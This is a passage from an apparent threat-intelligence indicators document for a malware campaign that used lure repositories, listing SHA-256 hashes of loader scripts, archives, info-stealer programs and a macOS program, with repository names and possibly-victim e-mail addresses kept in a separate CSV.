The 604 lure repositories are listed only in [indicators.csv](indicators.csv). 324 e-mail addresses are listed only in [indicators.csv](indicators.csv), because they may belong to victims.

## Files

| SHA-256 | Type |
| --- | --- |
| `fbaeb724f58c6c90c38e1af9333b265dabe6e6f78509b47a21da9f9db0db23ec` | loader script |
| `75cae8dc8680c83a30588f24bfb2902071396117b8fd48a982f8ab8d031ecc9d` | loader script |
| `df3a3973900153a363e21385ca3394addac8d52c7547827dc334ebff75ee451b` | archive |
| `9f293cda819b74342bb598291010ee02a96af71eb2dabc7ab4c94edea21afa9c` | info-stealer program |
| `9974033ff14688dba81c1e48a8cf0d4237815ea4c185c8a09fe584812457b576` | info-stealer program |
| `8a826a8d766d2fe7b0106e9435f319d8db02178a93a74cbdfa43c9094bf0c334` | archive |
| `eef29c3207e463e789555d227c0aae4013cd0d457f80c157b7eb59dcce89ba6f` | macOS program |
| `7bc6e086ef46bf96d8badefc7905be41f1bd17ad14b5bc117d0bae55c1c3b368` | loader script |
| `ece811d41f71e1bd20791cc5a228adb5d04b905d1307cb27608b80dfce1befcb` | loader script |
| `366a763fcd6980a1954d05c0625306ff1db57d0902376961efbc0c4e2b0c0d80` | loader script |
| `0d13e956cd34db3481e7998ae91efffb75be7c7288061532358c977599ec1c92` | loader script |
| `d23249e920c854fe164984758b301a382de651fae41d3ec72cebe94e617dccf5` | loader script |
| `2b193f35339749b450708d93cead7c9721932663594afb10cd7e03029e2220c4` | loader script |
